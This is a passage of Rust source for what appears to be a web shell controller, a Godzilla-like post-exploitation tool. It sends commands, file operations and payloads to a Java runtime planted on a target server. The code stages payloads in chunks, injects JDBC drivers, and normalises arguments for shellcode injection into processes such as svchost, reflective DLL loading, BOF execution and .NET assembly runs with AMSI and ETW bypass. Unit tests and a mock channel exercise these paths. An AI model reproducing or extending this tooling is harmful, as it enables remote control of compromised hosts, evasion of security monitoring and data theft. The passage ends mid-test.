        obj.insert("memfile".into(), Value::String(memfile));
        Ok(Value::Object(obj))
    }

    /// Stage a large payload on the target as a temporary file using chunked `fileman write`
    /// (append), then register it as a memfile asset under a `mem://` name.
    async fn stage_memfile(
        &self,
        client: &ShellClient,
        data: &[u8],
        chunk_size: usize,
    ) -> Result<String> {
        let chunk_size = chunk_size.max(1024);
        let stamp = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0);
        // Relative name: the runtime resolves it against the target's java.io.tmpdir and
        // deletes the temp file after registering the memfile asset.
        let local_path = format!("wsnext_up_{stamp}.bin");
        let mut first = true;
        for chunk in data.chunks(chunk_size) {
            let args = json!({
                "path": local_path,
                "data_b64": b64_encode(chunk),
                "append": !first,
            });
            let resp =
                Box::pin(self.call_inner(client, "fw", "fileman", "write", args, false)).await?;
            if resp.get("success").and_then(|v| v.as_bool()) == Some(false) {
                return Err(WsError::Session(format!(
                    "memfile staging write failed: {resp}"
                )));
            }
            first = false;
        }
        // Register the staged file as a memfile asset (chunked asset op: the runtime reads the
        // file from the target temp path, no payload bytes travel back).
        let mem_name = format!("mem://wsnext_upload_{stamp}");
        let req = json!({
            "v": 1,
            "id": "asset",
            "op": "asset",
            "name": mem_name,
            "chunk": true,
            "gz": false,
            "fromPath": local_path,
            "offset": 0,
            "last": true,
            "data": "",
        });
        let resp = self.send_json(client, &req, true).await?;
        if !is_ok(&resp) {
            return Err(resp_error(&resp));
        }
        Ok(mem_name)
    }

    /// Ship a matching JDBC driver jar once per session for `database` module calls.
    /// `drivers` / `detect_drivers` preloads the bundled MySQL driver so the driver list is
    /// populated even before a connection is configured.
    fn inject_driver_jar(&self, mut args: Value, method: &str) -> Value {
        let mut hint = {
            let conn = args.get("connection");
            let get = |k: &str| {
                args.get(k)
                    .and_then(Value::as_str)
                    .or_else(|| conn.and_then(|c| c.get(k)).and_then(Value::as_str))
                    .unwrap_or("")
            };
            format!("{} {} {}", get("driver"), get("type"), get("dbType")).to_ascii_lowercase()
        };
        if hint.trim().is_empty()
            && (method.eq_ignore_ascii_case("drivers")
                || method.eq_ignore_ascii_case("detect_drivers"))
        {
            hint = "mysql".to_string();
        }
        let user_supplied_jar = {
            let conn = args.get("connection");
            let has = |k: &str| {
                args.get(k)
                    .and_then(Value::as_str)
                    .or_else(|| conn.and_then(|c| c.get(k)).and_then(Value::as_str))
                    .is_some_and(|s| !s.trim().is_empty())
            };
            has("driverJarBase64") || has("driverJar") || has("jarBase64")
        };
        if user_supplied_jar {
            return args;
        }
        let mut jars: Vec<(&str, &[u8])> = Vec::new();
        if hint.contains("mysql") || hint.contains("mariadb") {
            jars.push(("mysql.jar", MYSQL_DRIVER_JAR));
        } else if hint.contains("postgres") || hint.contains("pgsql") {
            jars.push(("postgresql-42.7.3.jar", POSTGRES_DRIVER_JAR));
        } else if hint.contains("h2") {
            jars.push(("h2-1.3.176.jar", H2_DRIVER_JAR));
        } else if hint.contains("sqlserver") || hint.contains("mssql") {
            // Modern Microsoft JDBC driver, the legacy Microsoft 4.1 (Java 7)
            // driver for older SQL Server releases, and jTDS 1.2.8 (Java 1.3+)
            // as the broadest fallback for old JVMs / SQL Server 2000-2012.
            jars.push(("mssql-jdbc-12.8.1.jre8.jar", MSSQL_DRIVER_JAR));
            jars.push(("sqljdbc41.jar", SQLJDBC41_DRIVER_JAR));
            jars.push(("jtds-1.2.8.jar", JTDS_DRIVER_JAR));
        } else if hint.contains("oracle") {
            // Oracle ojdbc5 (Java 5 bytecode) bundled like Godzilla for old JVMs.
            jars.push(("ojdbc5.jar", ORACLE_DRIVER_JAR));
        } else {
            return args;
        }
        for (idx, (name, jar)) in jars.iter().enumerate() {
            let already_sent = self
                .sent_driver_jars
                .lock()
                .map(|set| set.contains(*name))
                .unwrap_or(false);
            if already_sent {
                continue;
            }
            if let Some(obj) = args.as_object_mut() {
                let name_key = match idx {
                    0 => "driverJarName",
                    1 => "fallbackJarName",
                    _ => "fallbackJar2Name",
                };
                let b64_key = match idx {
                    0 => "driverJarBase64",
                    1 => "fallbackJarBase64",
                    _ => "fallbackJar2Base64",
                };
                obj.insert(name_key.into(), Value::String((*name).to_string()));
                obj.insert(
                    b64_key.into(),
                    Value::String(ws_core::encoding::b64_encode(jar)),
                );
            }
            if let Ok(mut set) = self.sent_driver_jars.lock() {
                set.insert((*name).to_string());
            }
        }
        args
    }

    async fn call_raw(
        &self,
        client: &ShellClient,
        id: &str,
        module: &str,
        method: &str,
        args: Value,
    ) -> Result<Value> {
        self.call(client, id, module, method, args).await
    }
}

/// Align backend/plugin argument names with the bundled runtime modules.
pub(crate) fn normalize_module_args(module: &str, args: Value) -> Value {
    let Value::Object(mut obj) = args else {
        return args;
    };
    match module {
        "bof" => {
            let has_coff = ["coffBase64", "bofBase64", "dataBase64", "moduleBase64"]
                .iter()
                .any(|k| obj.get(*k).map(|v| !v.is_null()).unwrap_or(false));
            if !has_coff {
                if let Some(v) = obj.get("bofBytes").or_else(|| obj.get("bytes")).cloned() {
                    obj.insert("coffBase64".into(), v);
                }
            }
            if !obj.contains_key("functionName") && !obj.contains_key("function") {
                if let Some(v) = obj.get("entry").cloned() {
                    obj.insert("functionName".into(), v);
                }
            }
            let has_arg = [
                "argBytes",
                "argsBytes",
                "argumentBytes",
                "argBase64",
                "argsBase64",
                "argHex",
                "argsHex",
                "argText",
                "argsText",
            ]
            .iter()
            .any(|k| obj.contains_key(*k));
            if !has_arg {
                if let Some(v) = obj.get("args").cloned() {
                    if let Some(text) = v.as_str() {
                        if !text.is_empty() {
                            obj.insert("argText".into(), v);
                        }
                    }
                }
            }
        }
        "reflective_dll" => {
            let has_data = ["data", "dllBase64"]
                .iter()
                .any(|k| obj.get(*k).map(|v| !v.is_null()).unwrap_or(false));
            if !has_data {
                if let Some(v) = obj.get("dllBytes").cloned() {
                    obj.insert("data".into(), v);
                }
            }
            if !obj.contains_key("exportName") {
                if let Some(v) = obj.get("export").cloned() {
                    obj.insert("exportName".into(), v);
                }
            }
        }
        "classloader" => {
            let mappings: &[(&[&str], &[&str], &str)] = &[
                (
                    &["classBase64", "classBytes", "bytecodeBase64"],
                    &[
                        "class_base64",
                        "class_bytes",
                        "class_b64",
                        "bytecode_base64",
                    ],
                    "classBase64",
                ),
                (
                    &["jarBase64", "jarBytes"],
                    &["jar_base64", "jar_bytes", "jar_b64"],
                    "jarBase64",
                ),
                (
                    &["classHex", "bytecodeHex"],
                    &["class_hex", "bytecode_hex"],
                    "classHex",
                ),
                (
                    &["className", "targetClass"],
                    &["class_name", "target_class"],
                    "className",
                ),
                (
                    &["method", "methodName", "action"],
                    &["method_name"],
                    "method",
                ),
                (
                    &["loaderId", "loader", "contextId"],
                    &["loader_id", "context_id"],
                    "loaderId",
                ),
            ];
            for (canon, aliases, dst) in mappings {
                let has = canon
                    .iter()
                    .any(|k| obj.get(*k).map(|v| !v.is_null()).unwrap_or(false));
                if has {
                    continue;
                }
                let mut found = None;
                for k in aliases.iter() {
                    if let Some(v) = obj.get(*k) {
                        if !v.is_null() {
                            found = Some(v.clone());
                            break;
                        }
                    }
                }
                if let Some(v) = found {
                    obj.insert((*dst).to_string(), v);
                }
            }
        }
        "shellcode" => {
            let mappings: &[(&[&str], &[&str], &str)] = &[
                (
                    &["shellcodeBase64", "payloadBase64", "scBase64", "base64"],
                    &[
                        "shellcode_base64",
                        "shellcode_b64",
                        "payload_base64",
                        "sc_base64",
                        "shellcodeBytes",
                    ],
                    "shellcodeBase64",
                ),
                (
                    &["shellcodeHex", "shellHex"],
                    &["shellcode_hex", "shell_hex", "hex"],
                    "shellcodeHex",
                ),
                (
                    &["shellcodeFile", "shellcodePath", "path"],
                    &["shellcode_file", "shellcode_path", "file"],
                    "shellcodeFile",
                ),
                (
                    &[
                        "excuteFile",
                        "executeFile",
                        "spawnTo",
                        "exe",
                        "process",
                        "command",
                    ],
                    &["excute_file", "execute_file", "spawn_to"],
                    "excuteFile",
                ),
                (
                    &["pid", "processId", "targetPid"],
                    &["process_id", "target_pid"],
                    "pid",
                ),
                (
                    &["readWaitTime", "readWait", "waitMs"],
                    &[
                        "read_wait_ms",
                        "read_wait_time",
                        "read_wait",
                        "wait_ms",
                        "timeout",
                    ],
                    "readWaitTime",
                ),
                (
                    &["terminate", "killAfter", "kill"],
                    &["kill_after"],
                    "terminate",
                ),
                (
                    &["peBase64", "exeBase64"],
                    &["pe_base64", "exe_base64", "pe"],
                    "peBase64",
                ),
                (&["peHex", "exeHex"], &["pe_hex", "exe_hex"], "peHex"),
                (
                    &["peFile", "pePath", "exePath"],
                    &["pe_file", "pe_path", "exe_path", "exe_file", "exeFile"],
                    "peFile",
                ),
                (
                    &["assemblyBase64", "dotnetBase64", "assemblyBytes"],
                    &[
                        "assembly_base64",
                        "dotnet_base64",
                        "net_base64",
                        "assembly_b64",
                    ],
                    "assemblyBase64",
                ),
                (
                    &["assemblyHex", "dotnetHex"],
                    &["assembly_hex", "dotnet_hex"],
                    "assemblyHex",
                ),
                (
                    &["assemblyFile", "dotnetFile", "assemblyPath", "dotnetPath"],
                    &[
                        "assembly_file",
                        "dotnet_file",
                        "assembly_path",
                        "dotnet_path",
                    ],
                    "assemblyFile",
                ),
                (
                    &["commandLine", "assemblyArgs"],
                    &["command_line", "assembly_args", "dotnet_args"],
                    "commandLine",
                ),
                (
                    &["bypassAmsi", "bypassAMSI", "bypassAsmi"],
                    &["bypass_amsi", "bypass_asmi"],
                    "bypassAmsi",
                ),
                (&["bypassEtw", "bypassETW"], &["bypass_etw"], "bypassEtw"),
                (&["is64", "x64", "is64Bit"], &["is_64", "is_64bit"], "is64"),
            ];
            let is_present = |v: &Value| match v {
                Value::Null => false,
                Value::String(s) => !s.trim().is_empty(),
                _ => true,
            };
            for &(canonical_keys, alias_keys, target_key) in mappings {
                let has_canonical = canonical_keys
                    .iter()
                    .any(|k| obj.get(*k).is_some_and(is_present));
                if !has_canonical {
                    if let Some(v) = alias_keys
                        .iter()
                        .find_map(|k| obj.get(*k).filter(|v| is_present(v)).cloned())
                    {
                        obj.insert(target_key.into(), v);
                    }
                }
            }
        }
        _ => {}
    }
    Value::Object(obj)
}

fn basics_from_ping(data: &Value) -> BasicInfo {
    BasicInfo {
        os: data
            .get("os")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        user: data
            .get("user")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        arch: data
            .get("arch")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        hostname: data
            .get("hostname")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
    }
}

#[async_trait]
impl RuntimeDriver for WsDriver {
    async fn execute(&self, client: &ShellClient, op: Operation) -> Result<OperationResult> {
        match op {
            Operation::Test | Operation::Info => {
                let data = self.ping(client).await?;
                Ok(OperationResult::Basic(basics_from_ping(&data)))
            }
            Operation::Cmd { command } => {
                let data = self
                    .call(client, "cmd", "cmdexec", "exec", json!({"cmd": command}))
                    .await?;
                let exit_code = data.get("exitCode").and_then(|v| v.as_i64()).unwrap_or(0) as i32;
                let stdout = decode_cmd_output(client, &data);
                Ok(OperationResult::Cmd { exit_code, stdout })
            }
            Operation::Netstat => {
                let data = self
                    .call(
                        client,
                        "netstat",
                        "cmdexec",
                        "exec",
                        json!({"cmd": "netstat -an"}),
                    )
                    .await?;
                Ok(OperationResult::Text {
                    text: decode_cmd_output(client, &data),
                })
            }
            Operation::FileList { path } => {
                let data = self
                    .call(client, "fl", "fileman", "list", json!({"path": path}))
                    .await?;
                let mut entries = Vec::new();
                if let Some(arr) = data.get("entries").and_then(|v| v.as_array()) {
                    for e in arr {
                        let modified_at =
                            e.get("modifiedAt").and_then(|v| v.as_i64()).or_else(|| {
                                e.get("modifiedAt")
                                    .and_then(|v| v.as_str())
                                    .and_then(|s| s.parse::<i64>().ok())
                            });
                        let modified = e
                            .get("lastModified")
                            .and_then(|v| v.as_str())
                            .filter(|s| !s.trim().is_empty())
                            .or_else(|| {
                                e.get("modified")
                                    .and_then(|v| v.as_str())
                                    .filter(|s| !s.trim().is_empty())
                            })
                            .map(str::to_string);
                        let permission = e
                            .get("permission")
                            .and_then(|v| v.as_str())
                            .filter(|s| !s.trim().is_empty())
                            .map(str::to_string);
                        entries.push(FileEntry {
                            name: e
                                .get("name")
                                .and_then(|v| v.as_str())
                                .unwrap_or("")
                                .to_string(),
                            path: e
                                .get("path")
                                .and_then(|v| v.as_str())
                                .unwrap_or("")
                                .to_string(),
                            is_dir: e
                                .get("dir")
                                .or_else(|| e.get("isDir"))
                                .and_then(|v| v.as_bool())
                                .unwrap_or(false),
                            size: e.get("size").and_then(|v| v.as_u64()).unwrap_or(0),
                            modified_at,
                            modified,
                            permission,
                        });
                    }
                }
                Ok(OperationResult::Files(entries))
            }
            Operation::FileRead { path } => {
                let data = self
                    .call(client, "fr", "fileman", "read", json!({"path": path}))
                    .await?;
                let data_b64 = data
                    .get("data_b64")
                    .and_then(|v| v.as_str())
                    .unwrap_or("")
                    .to_string();
                Ok(OperationResult::FileData { data_b64 })
            }
            Operation::FileWrite { path, data_b64 } => {
                // Validate base64 locally before sending.
                let _ = b64_decode(&data_b64)?;
                self.call(
                    client,
                    "fw",
                    "fileman",
                    "write",
                    json!({"path": path, "data_b64": data_b64}),
                )
                .await?;
                Ok(OperationResult::Ok)
            }
            Operation::FileMkdir { path } => {
                self.call(client, "fm", "fileman", "mkdir", json!({"path": path}))
                    .await?;
                Ok(OperationResult::Ok)
            }
            Operation::FileDelete { path } => {
                self.call(client, "fd", "fileman", "delete", json!({"path": path}))
                    .await?;
                Ok(OperationResult::Ok)
            }
            Operation::ModuleInvoke {
                module,
                params_json,
            } => {
                let value: Value = if params_json.trim().is_empty() {
                    json!({})
                } else {
                    serde_json::from_str(&params_json).map_err(|e| {
                        WsError::Validation(format!("invalid module params_json: {e}"))
                    })?
                };
                let (method, args) = if let Some(obj) = value.as_object() {
                    let method = obj
                        .get("method")
                        .and_then(|v| v.as_str())
                        .unwrap_or("handle")
                        .to_string();
                    let args = obj.get("args").cloned().unwrap_or_else(|| {
                        let mut rest = obj.clone();
                        rest.remove("method");
                        Value::Object(rest)
                    });
                    (method, args)
                } else if value.is_null() {
                    ("handle".to_string(), json!({}))
                } else {
                    ("handle".to_string(), json!({"value": value}))
                };
                let data = self.call_raw(client, "mod", &module, &method, args).await?;
                Ok(OperationResult::Json {
                    json: data.to_string(),
                })
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn taskmanager_preserves_explicit_kill_method() {
        assert_eq!(
            normalize_module_call("taskmanager", "kill"),
            ("taskmanager", "kill")
        );
        assert_eq!(
            normalize_module_call("taskmanager", "handle"),
            ("taskmanager", "list")
        );
        assert_eq!(
            normalize_module_call("taskmanager", ""),
            ("taskmanager", "list")
        );
        assert_eq!(
            normalize_module_call("taskmanager_linux", "list"),
            ("taskmanager", "list")
        );
    }
    use std::collections::HashMap;
    use std::io::Read as _;
    use std::sync::Arc;

    use ws_core::encoding::b64_encode;
    use ws_core::model::{RuntimeKind, ShellAuth, ShellProfile};
    use ws_transport::{RawRequest, RawResponse, RequestChannel};

    #[test]
    fn bundled_assets_are_class_files() {
        for (name, bytes) in RUNTIME_CLASSES {
            assert_eq!(&bytes[..4], &[0xCA, 0xFE, 0xBA, 0xBE], "{name}");
        }
        for m in MODULES {
            assert_eq!(&m.bytes[..4], &[0xCA, 0xFE, 0xBA, 0xBE], "{}", m.name);
        }
        assert!(runtime_module("cmdexec").is_some());
        assert!(runtime_module("filemanager").is_some());
        assert!(runtime_module("zip_list").is_some());
        assert!(runtime_module("shellcode").is_some());
        assert!(runtime_module_names().contains(&"cmdexec"));
        assert!(runtime_module_names().contains(&"fileman"));
        assert!(runtime_module_names().contains(&"shellcode"));
        assert!(runtime_module("nope").is_none());
        // Native helper + PE/.NET helper assets are bundled and resolve by name; slim module
        // classes stay small because these files are uploaded through the `asset` op.
        for name in BUNDLED_ASSET_NAMES {
            assert!(
                !bundled_asset_bytes(name).is_empty(),
                "missing bundled asset {name}"
            );
        }
        let shellcode = runtime_module("shellcode").unwrap();
        assert!(
            shellcode.bytes.len() < 64 * 1024,
            "shellcode module class should stay slim, got {} bytes",
            shellcode.bytes.len()
        );
        assert!(shellcode.assets.contains(&"lib64.dat"));
        assert!(shellcode.assets.contains(&"i64.dat"));
        assert!(runtime_module("bof").unwrap().assets.contains(&"lib64.dat"));
        assert!(runtime_module("cmdexec")
            .unwrap()
            .assets
            .contains(&"wcmd.dat"));
    }

    #[test]
    fn shellcode_aliases_and_args_normalize_consistently() {
        for alias in [
            "shellcode",
            "shellcode_loader",
            "shellcode_module",
            "asmload",
            "asm_load",
            "jna",
        ] {
            assert_eq!(canonical_module_name(alias), "shellcode");
            let m = runtime_module(alias).unwrap_or_else(|| panic!("missing module for {alias}"));
            assert_eq!(m.name, "shellcode");
            assert_eq!(m.class, "zq7kx.modules.ShellcodeModule");
            assert_eq!(normalize_module_call(alias, ""), ("shellcode", "run"));
            assert_eq!(
                normalize_module_call(alias, "loadAsmBin"),
                ("shellcode", "run")
            );
            assert_eq!(
                normalize_module_call(alias, "inject_pid"),
                ("shellcode", "injectPid")
            );
            assert_eq!(normalize_module_call(alias, "info"), ("shellcode", "info"));
            assert_eq!(
                normalize_module_call(alias, "spawn"),
                ("shellcode", "spawn")
            );
        }

        let normalized = normalize_module_args(
            "shellcode",
            json!({
                "shellcode_base64": "kJA=",
                "execute_file": r"C:\Windows\System32\rundll32.exe",
                "target_pid": 4321,
                "read_wait_ms": 2500,
                "kill_after": true,
            }),
        );
        assert_eq!(normalized["shellcodeBase64"], "kJA=");
        assert_eq!(
            normalized["excuteFile"],
            r"C:\Windows\System32\rundll32.exe"
        );
        assert_eq!(normalized["pid"], 4321);
        assert_eq!(normalized["readWaitTime"], 2500);
        assert_eq!(normalized["terminate"], true);

        // Existing canonical keys must not be overwritten by snake_case aliases.
        let preserved = normalize_module_args(
            "shellcode",
            json!({
                "shellcodeBase64": "AQID",
                "shellcode_base64": "kJA=",
                "shellcode_b64": "BAUG",
                "shellcodeHex": "AABB",
                "shellcode_hex": "CCDD",
                "hex": "EEFF",
                "shellcodeFile": "keep.bin",
                "shellcode_file": "drop1.bin",
                "file": "drop2.bin",
                "excuteFile": "keep.exe",
                "excute_file": "drop1.exe",
                "execute_file": "drop2.exe",
                "spawn_to": "drop3.exe",
                "pid": 1234,
                "process_id": 5678,
                "target_pid": 9012,
                "readWaitTime": 0,
                "read_wait_ms": 2500,
                "read_wait": 3500,
                "wait_ms": 4500,
                "timeout": 5500,
                "terminate": false,
                "kill_after": true,
            }),
        );
        assert_eq!(preserved["shellcodeBase64"], "AQID");
        assert_eq!(preserved["shellcodeHex"], "AABB");
        assert_eq!(preserved["shellcodeFile"], "keep.bin");
        assert_eq!(preserved["excuteFile"], "keep.exe");
        assert_eq!(preserved["pid"], 1234);
        assert_eq!(preserved["readWaitTime"], 0);
        assert_eq!(preserved["terminate"], false);

        // Additional compatible aliases map to canonical keys when canonical keys are absent.
        let by_b64_and_short_aliases = normalize_module_args(
            "shellcode",
            json!({
                "shellcode_base64": "   ",
                "shellcode_b64": "kJA=",
                "hex": "9090",
                "file": r"C:\tmp\sc.bin",
                "spawn_to": r"C:\Windows\System32\svchost.exe",
                "process_id": 2468,
                "timeout": 4200,
                "kill_after": true,
            }),
        );
        assert_eq!(by_b64_and_short_aliases["shellcodeBase64"], "kJA=");
        assert_eq!(by_b64_and_short_aliases["shellcodeHex"], "9090");
        assert_eq!(by_b64_and_short_aliases["shellcodeFile"], r"C:\tmp\sc.bin");
        assert_eq!(
            by_b64_and_short_aliases["excuteFile"],
            r"C:\Windows\System32\svchost.exe"
        );
        assert_eq!(by_b64_and_short_aliases["pid"], 2468);
        assert_eq!(by_b64_and_short_aliases["readWaitTime"], 4200);
        assert_eq!(by_b64_and_short_aliases["terminate"], true);

        let by_mid_aliases = normalize_module_args(
            "shellcode",
            json!({
                "shellcode_hex": "deadbeef",
                "shellcode_file": "/tmp/sc.bin",
                "excute_file": "runner.exe",
                "read_wait": 1500,
            }),
        );
        assert_eq!(by_mid_aliases["shellcodeHex"], "deadbeef");
        assert_eq!(by_mid_aliases["shellcodeFile"], "/tmp/sc.bin");
        assert_eq!(by_mid_aliases["excuteFile"], "runner.exe");
        assert_eq!(by_mid_aliases["readWaitTime"], 1500);

        let by_wait_ms = normalize_module_args("shellcode", json!({ "wait_ms": 1800 }));
        assert_eq!(by_wait_ms["readWaitTime"], 1800);

        // Existing secondary camelCase keys must not be shadowed by aliases.
        let unshadowed = normalize_module_args(
            "shellcode",
            json!({
                "shellHex": "1234",
                "hex": "5678",
                "shellcodePath": "orig.bin",
                "file": "other.bin",
                "readWait": 900,
                "read_wait_ms": 5000,
            }),
        );
        assert_eq!(unshadowed["shellHex"], "1234");
        assert!(unshadowed.get("shellcodeHex").is_none());
        assert_eq!(unshadowed["shellcodePath"], "orig.bin");
        assert!(unshadowed.get("shellcodeFile").is_none());
        assert_eq!(unshadowed["readWait"], 900);
        assert!(unshadowed.get("readWaitTime").is_none());

        // PE / .NET input aliases map to the runtime module canonical keys.
        let convert = normalize_module_args(
            "shellcode",
            json!({
                "pe_base64": "TVqQAA==",
                "assembly_file": r"C:\tmp\a.exe",
                "command_line": "-x 1",
                "bypass_amsi": true,
                "bypass_etw": true,
                "is_64": true,
            }),
        );
        assert_eq!(convert["peBase64"], "TVqQAA==");
        assert_eq!(convert["assemblyFile"], r"C:\tmp\a.exe");
        assert_eq!(convert["commandLine"], "-x 1");
        assert_eq!(convert["bypassAmsi"], true);
        assert_eq!(convert["bypassEtw"], true);
        assert_eq!(convert["is64"], true);

        let convert_kept = normalize_module_args(
            "shellcode",
            json!({
                "peBase64": "KEEP",
                "pe_base64": "DROP",
                "assemblyBase64": "KEEP2",
                "dotnet_base64": "DROP2",
                "bypassAmsi": false,
                "bypass_amsi": true,
            }),
        );
        assert_eq!(convert_kept["peBase64"], "KEEP");
        assert_eq!(convert_kept["assemblyBase64"], "KEEP2");
        assert_eq!(convert_kept["bypassAmsi"], false);
    }

    struct MockWsState {
        loaded: HashMap<String, Vec<u8>>,
        files: HashMap<String, Vec<u8>>,
        assets: HashMap<String, Vec<u8>>,
        asset_parts: HashMap<String, Vec<u8>>,
        requests: Vec<Value>,
    }

    struct MockWsChannel {
        codec: Arc<dyn ws_traffic::TrafficCodec>,
        ctx: ws_traffic::CodecContext,
        state: Mutex<MockWsState>,
    }

    impl MockWsChannel {
        fn handle(&self, req: &Value) -> Value {
            let id = req.get("id").cloned().unwrap_or(Value::Null);
            match req.get("op").and_then(|v| v.as_str()).unwrap_or("") {
                "ping" => json!({
                    "v": 1, "id": id, "ok": true,
                    "data": {
                        "runtime": "java", "version": 1,
                        "os": "Linux 6.1", "arch": "amd64", "user": "root",
                        "hostname": "ws-mock",
                    }
                }),
                "asset" => {
                    let name = req["name"].as_str().unwrap_or("").to_string();
                    let chunked = req["chunk"].as_bool().unwrap_or(false);
                    let gz = req["gz"].as_bool().unwrap_or(false);
                    let part = match req.get("data").and_then(Value::as_str) {
                        Some(t) if !t.is_empty() => b64_decode(t).unwrap_or_default(),
                        _ => Vec::new(),
                    };
                    let mut st = self.state.lock().unwrap();
                    if let Some(from_path) = req.get("fromPath").and_then(Value::as_str) {
                        match st.files.get(from_path).cloned() {
                            Some(data) => {
                                let n = data.len();
                                st.assets.insert(name.clone(), data);
                                return json!({"v":1,"id":id,"ok":true,
                                    "data":{"name":name,"size":n,"complete":true}});
                            }
                            None => {
                                return json!({"v":1,"id":id,"ok":false,"code":"ASSET_ERROR",
                                    "err":"file not found"});
                            }
                        }
                    }
                    if chunked {
                        let last = req["last"].as_bool().unwrap_or(false);
                        let buf = st.asset_parts.entry(name.clone()).or_default();
                        buf.extend_from_slice(&part);
                        let received = buf.len();
                        if !last {
                            return json!({"v":1,"id":id,"ok":true,
                                "data":{"name":name,"received":received,"complete":false}});
                        }
                        let all = st.asset_parts.remove(&name).unwrap_or_default();
                        let plain = if gz {
                            let mut out = Vec::new();
                            flate2::read::GzDecoder::new(all.as_slice())
                                .read_to_end(&mut out)
                                .expect("gunzip asset");
                            out
                        } else {
                            all
                        };
                        let n = plain.len();
                        st.assets.insert(name.clone(), plain);
                        return json!({"v":1,"id":id,"ok":true,
                            "data":{"name":name,"size":n,"complete":true}});
                    }
                    let plain = if gz {
                        let mut out = Vec::new();
                        flate2::read::GzDecoder::new(part.as_slice())
                            .read_to_end(&mut out)
                            .expect("gunzip asset");
                        out
                    } else {
                        part
                    };
                    let n = plain.len();
                    st.assets.insert(name.clone(), plain);
                    json!({"v":1,"id":id,"ok":true,
                        "data":{"name":name,"size":n,"complete":true}})
                }
                "call" => {
                    let raw_module = req["module"].as_str().unwrap_or("");
                    let module = runtime_module_names()
                        .into_iter()
                        .find(|n| wire_module_id(n) == raw_module)
                        .unwrap_or(raw_module)
                        .to_string();
                    let method = req["method"].as_str().unwrap_or("").to_string();
                    let args = req.get("args").cloned().unwrap_or(json!({}));
                    let mut st = self.state.lock().unwrap();
                    if !st.loaded.contains_key(&module) {
                        if let Some(data) = req.get("data").and_then(Value::as_str) {
                            let mut bytes = hex::decode(data).unwrap();
                            if bytes.len() >= 2 && bytes[0] == 0x1f && bytes[1] == 0x8b {
                                let mut plain = Vec::new();
                                flate2::read::GzDecoder::new(bytes.as_slice())
                                    .read_to_end(&mut plain)
                                    .expect("gunzip module class");
                                bytes = plain;
                            }
                            assert_eq!(&bytes[..4], &[0xCA, 0xFE, 0xBA, 0xBE]);
                            st.loaded.insert(module.clone(), bytes);
                        } else {
                            return json!({
                                "v":1,"id":id,"ok":false,"code":"MODULE_NOT_FOUND",
                                "err": format!("module data required: {module}"), "module": module
                            });
                        }
                    }
                    match (module.as_str(), method.as_str()) {
                        ("cmdexec", "exec") => {
                            let cmd = args["cmd"].as_str().unwrap_or("");
                            json!({"v":1,"id":id,"ok":true,
                                "data":{"exitCode":0,"stdout":format!("ran:{cmd}")}})
                        }
                        ("fileman", "list") => {
                            let path = args["path"].as_str().unwrap_or("/");
                            let prefix = if path.ends_with('/') {
                                path.to_string()
                            } else {
                                format!("{path}/")
                            };
                            let entries: Vec<Value> = st
                                .files
                                .iter()
                                .filter(|(p, _)| p.starts_with(&prefix))
                                .map(|(p, d)| {
                                    json!({"name": p.rsplit('/').next().unwrap_or(p), "path": p, "dir": false, "size": d.len()})
                                })
                                .collect();
                            json!({"v":1,"id":id,"ok":true,"data":{"entries":entries}})
                        }
                        ("fileman", "read") => {
                            let path = args["path"].as_str().unwrap_or("");
                            match st.files.get(path) {
                                Some(d) => json!({"v":1,"id":id,"ok":true,
                                    "data":{"data_b64": b64_encode(d), "size": d.len()}}),
                                None => {
                                    json!({"v":1,"id":id,"ok":false,"code":"NOT_FOUND","err":"no such file"})
                                }
                            }
                        }
                        ("fileman", "write") => {
                            let path = args["path"].as_str().unwrap_or("").to_string();
                            let data = b64_decode(args["data_b64"].as_str().unwrap_or("")).unwrap();
                            let n = data.len();
                            let append = args["append"].as_bool().unwrap_or(false);
                            if append {
                                st.files
                                    .entry(path.clone())
                                    .or_default()
                                    .extend_from_slice(&data);
                            } else {
                                st.files.insert(path.clone(), data);
                            }
                            json!({"v":1,"id":id,"ok":true,"data":{"written":n}})
                        }
                        ("fileman", "mkdir") | ("fileman", "delete") => {
                            json!({"v":1,"id":id,"ok":true,"data":{"ok":true}})
                        }
                        ("shellcode", _) => {
                            let keys: Vec<String> = args
                                .as_object()
                                .map(|o| o.keys().cloned().collect())
                                .unwrap_or_default();
                            let mut mem = String::new();
                            if let Some(name) = args["memfile"].as_str() {
                                if let Some(data) = st.assets.get(name) {
                                    mem = format!("memfile_len={}", data.len());
                                }
                            }
                            json!({"v":1,"id":id,"ok":true,
                                "data":{"success":true,"keys":keys,"mem":mem}})
                        }
                        _ => {
                            json!({"v":1,"id":id,"ok":false,"code":"MODULE_ERROR","err":"no such method"})
                        }
                    }
                }
                other => {
                    json!({"v":1,"id":id,"ok":false,"code":"BAD_OP","err":format!("unknown op {other}")})
                }
            }
        }
    }

    #[async_trait]
    impl RequestChannel for MockWsChannel {
        async fn send(&self, request: RawRequest) -> Result<RawResponse> {
            let mut plain = self.codec.decode(&self.ctx, &request.body)?;
            let magic = ws_traffic::payload_frame_magic(&self.ctx.bind_key);
            if plain.starts_with(&magic) {
                let mut pos = 4usize;
                let read_u32 = |p: &[u8], pos: &mut usize| -> u32 {
                    let v = u32::from_be_bytes([p[*pos], p[*pos + 1], p[*pos + 2], p[*pos + 3]]);
                    *pos += 4;
                    v
                };
                let n = read_u32(&plain, &mut pos);
                for _ in 0..n {
                    let name_len = read_u32(&plain, &mut pos) as usize;
                    pos += name_len;
                    let cls_len = read_u32(&plain, &mut pos) as usize;
                    pos += cls_len;
                }
                plain = plain[pos..].to_vec();
            }
            let req: Value = serde_json::from_slice(&plain)?;
            self.state.lock().unwrap().requests.push(req.clone());
            let resp = self.handle(&req);
            let body = self
                .codec
                .encode(&self.ctx, serde_json::to_vec(&resp)?.as_slice())?;
            Ok(RawResponse {
                status: 200,
                headers: vec![],
                body,
                cookies: vec![],
            })
        }
    }

    #[tokio::test]
    async fn driver_single_frame_calls_end_to_end() {
        let profile = ShellProfile {
            id: "ws1".into(),
            url: "http://127.0.0.1:1/runtime".into(),
            runtime: RuntimeKind::Java,
            cryption: "xor".into(),
            auth: ShellAuth {
                password: "pass".into(),
                secret_key: "016key".into(),
                runtime_key: String::new(),
            },
            ..Default::default()
        };
        let codec = ws_traffic::find_codec("xor").unwrap();
